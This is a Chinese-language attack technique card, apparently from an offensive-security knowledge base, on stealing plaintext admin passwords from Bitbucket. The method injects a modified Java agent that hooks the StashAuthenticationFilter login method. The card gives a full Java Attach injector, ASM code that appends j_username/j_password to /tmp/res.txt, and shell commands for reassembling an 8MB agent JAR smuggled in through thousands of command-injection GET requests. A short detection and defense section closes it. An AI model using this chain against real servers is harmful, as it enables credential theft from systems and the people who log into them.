---
id: web-java-classloader-javaagent-login-filter-plaintext-capture
title: Java Agent Hook 登录过滤器记录明文口令：改造周瑜（ZhouYu）Agent 注入 Bitbucket，命令注入分片上传 8MB JAR
type: scenario
domain: web
path: web/java/classloader
technique: javaagent-login-filter-plaintext-credential-hook
aliases:
- JavaAgent 记录明文密码
- 周瑜 ZhouYu
- StashAuthenticationFilter
- Bitbucket 内存 Agent 抓密码
- VirtualMachine.loadAgent
- j_atl_security_check
- base64 分片 GET 上传
tags:
- java
- java-agent
- attach
- instrumentation
- asm
- credential-access
- plaintext-password
- bitbucket
- atlassian
- webshell-less
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V742
  verified_at: '2026-11-14T08:10:05+08:00'
  notes: 已对照原文与34张图核对：图07 原 hook 对 j_atl_security_check 认证请求无效、图08 hook 列表改为 StashAuthenticationFilter.createContextFromQueryParameters（该条目 descriptor 原文为通配 *，卡内原先给出的完整 descriptor 已按图修正）、图09 ASM 插入 j_password/j_username 写 /tmp/res.txt、图10 分片上传 2316 个请求、图11 cd /tmp&&java Attach|base64 -w 0 回显 insert success、图12 cat /tmp/res.txt 回显 admin:Bitbucket@2023@7Bits@coolboy，+ 换 * 与 sed 去换行解码流程均与原文一致；dedup 候选为 HttpServlet Jar loader/JVMTI 内存马等其他用法，非同一链。未验证点：Agent/注入器未复跑，原文未给完整方法 descriptor；frontmatter 无 sources/source_url（来源 xz.aliyun.com/news/11862）。
---

## 一句话结论

在已取得 Java 服务（文章为 Bitbucket）同用户命令执行的前提下，用 Attach API 把改写过的字节码 Hook Agent（周瑜 ZhouYu）注入目标 JVM，并将插桩点从通用 Servlet 方法换成产品的登录过滤器（Bitbucket 的 `StashAuthenticationFilter.createContextFromQueryParameters`），即可在管理员登录时读取 `j_username`/`j_password` 并落盘为明文；当目标不出网、只能通过命令注入的 GET 请求操作时，可把约 8MB 的 Agent JAR base64 切片后用上千个 GET 请求分片上传再注入。

## 原理

- Java Agent 通过 `VirtualMachine.attach(pid).loadAgent(jarPath)` 在目标 JVM 内调用 `agentmain`；Agent 注册 `ClassFileTransformer`/ASM 改写目标方法体，方法入口插入的代码可以拿到该方法的参数（`$1` 即 `HttpServletRequest`），从而读取表单字段。
- 通用 hook 点不可行：周瑜原版 Hook 的是 `HttpServlet.service` 一类方法，但 Bitbucket 的登录走 Spring Security 过滤器链，`POST /j_atl_security_check` 的表单参数在 `StashAuthenticationFilter` 内被消费，Servlet 层拿不到认证请求；文章实测原 hook 列表对认证请求无效，改 hook 列表为 `com.atlassian.stash.internal.spring.security.StashAuthenticationFilter#createContextFromQueryParameters`（原文图 08 中该条目的方法描述符写为通配 `*`）后才命中。
- 插入的代码在方法入口执行：`request.getParameter("j_password")`、`request.getParameter("j_username")`，拼接成 `username:password` 后以追加模式写入 `/tmp/res.txt`，攻击者稍后读取文件即得明文口令。
- 为什么选内存路线而不是改文件：当前权限只有 Bitbucket 服务账户，无法修改前端 JS 或 `login.jsp`（且该产品没有这样的入口）；Agent 在 JVM 进程内改的是认证逻辑本身，不依赖文件写权限。
- 交付难点：Agent 带依赖打包约 8MB；目标不出网且只有命令注入回显（还有特殊字符截断）。文章把 JAR base64 后切片，用脚本逐片发 GET 请求写入/追加到 `/var/tmp/1.txt`。`+` 会被 URL 解码成空格，所以切片时用 `*` 代替 `+`；命令输出会引入换行，上传后需用 `sed` 去掉再解码。

## 触发条件

- 已获得目标 Java 服务（Bitbucket Server/Data Center）同用户命令执行（如通过 CVE-2022-36804）。
- 目标 JVM 未禁用 Attach（未设 `-XX:+DisableAttachMechanism`），`com.sun.tools.attach` 可用（Bitbucket 自带 JDK 环境），`/tmp` 可写。
- 能确定登录处理类与方法（产品相关；需要先在本机/同版本环境调试 hook 列表）。
- 管理员或目标账号会再次发起登录（等待即可；文章等待几分钟后拿到凭据）。

## 利用步骤

1. 确定目标登录实现：抓包确认提交端点（如 `/j_atl_security_check`）与框架（Spring Security/过滤器链），反编译/调试定位处理表单的方法与 descriptor。
2. 改造 Agent：以 threedr3am/ZhouYu（文章用 7BitsTeam 的 ZhouYu-changed）为基础，把 hook 方法列表替换为目标登录方法，并插入读取 `j_password`/`j_username` 写文件的代码；连同 ASM 等依赖编译为 fat JAR（文中约 8MB）。
3. 分片上传（无出网、仅 GET 命令注入）：
   - 本地 `base64 -w0 agent.jar`，按固定长度切片，把片段中的 `+` 替换为 `*`（避免 URL 解码为空格）。
   - 脚本逐片发 GET，让命令把片段追加到 `/var/tmp/1.txt`；文中 8MB 文件用了 2000 多个请求。
4. 组装并解码：

```bash
sed ":a;N;s/\n//g;ta" /var/tmp/1.txt > /var/tmp/2.txt
sed -i "s/*/+/g" /var/tmp/2.txt
cat /var/tmp/2.txt | base64 -d > /tmp/agent-1.0-SNAPSHOT.jar
```

5. 在目标机上编译并运行注入器（利用目标自带 JDK），按进程名匹配 JVM 后 `loadAgent`：

```java
import com.sun.tools.attach.VirtualMachine;
import com.sun.tools.attach.VirtualMachineDescriptor;
import java.io.File;
import java.util.List;

public class Attach {
    public static void main(String[] args) throws Exception {
        String agentFile = new File("/tmp/agent-1.0-SNAPSHOT.jar").getCanonicalPath();
        List<VirtualMachineDescriptor> vmList = VirtualMachine.list();
        for (VirtualMachineDescriptor vmd : vmList) {
            if (vmd.displayName().contains("BitbucketServer") || "".equals(vmd.displayName())) {
                VirtualMachine vm = VirtualMachine.attach(vmd);
                if ("".equals(vmd.displayName()) && !vm.getSystemProperties().containsKey("catalina.home")) {
                    continue;
                }
                vm.loadAgent(agentFile);
                System.out.println("insert success");
                vm.detach();
                return;
            }
        }
        System.out.println("No BitbucketServer Virtual Machine found.");
    }
}
```

6. 等待管理员登录，读取 `/tmp/res.txt` 得到明文账号密码（文章成功取得账户密码，随后用于读取代码仓库/源码）。

## PoC

Agent 插入到 `createContextFromQueryParameters` 方法入口的代码（对应原文图 09 的 ASM 插入片段；此处略去原文的 `try {`/`catch` 与 `password!=null`/`username!=null` 判断）：

```java
.append("javax.servlet.http.HttpServletRequest request = $1;")
.append("String password=request.getParameter(\"j_password\");")
.append("String username=request.getParameter(\"j_username\");")
.append("String r=username+\":\"+password;")
.append("byte[] res = r.getBytes();")
.append("java.io.File newTextFile = new java.io.File(\"/tmp/res.txt\");")
.append("java.io.FileOutputStream fw = new java.io.FileOutputStream(newTextFile,true);")
.append("fw.write(res);")
.append("fw.close();")
```

注入成功后，文章在 Web 界面触发登录并在 `/tmp/res.txt` 中读到 `用户名:口令`。

## 变体与关联

- 同一 Attach + 字节码改写原语可做认证绕过、业务逻辑篡改（见 `web-java-classloader-asm-retransform-auth-bypass`）或注册内存马；本卡是“凭证记录”这一具体用法，hook 点需按产品调整（Spring Security 可换 `UsernamePasswordAuthenticationFilter.attemptAuthentication`、Shiro 可换凭证校验方法等）。
- 分片 GET 上传技巧适用于任何“只能 GET、有回显截断、不出网”的命令注入点；如果 Bitbucket 内有可写项目，也可把 JAR 提交到仓库后用 curl 拉取，文章因无项目权限才走分片。
- 与 JDBC 驱动 SPI 劫持（`web-java-classloader-jdbc-driver-spi-credential-theft`）同属“在 Java 运行时截获明文凭据”，区别是本卡改的是登录处理逻辑、不依赖数据库栈。

## 检测与防御

- 监控 `/tmp/.attach_pid*`、`/tmp/.java_pid*`、SIGQUIT 与 JVM 日志 `A Java agent has been loaded dynamically`；高安全场景启用 `-XX:+DisableAttachMechanism`。
- JFR 记录 `jdk.RetransformClasses`/`jdk.ClassRedefinition` 事件并审计发起线程（Attach Listener）与目标类。
- 限制 Bitbucket 服务账户的命令执行能力与 `/tmp` 可写可执行权限；及时修复命令注入入口（如 CVE-2022-36804），这是本链路的前置。
- 审计 Web 应用目录与 `/tmp` 中的异常 JAR；对服务进程的 `loadAgent`/instrumentation 行为建立基线告警。
- 凭据侧：管理员登录后若发现异常，轮换口令并排查主机；避免服务账户口令在多个系统复用。
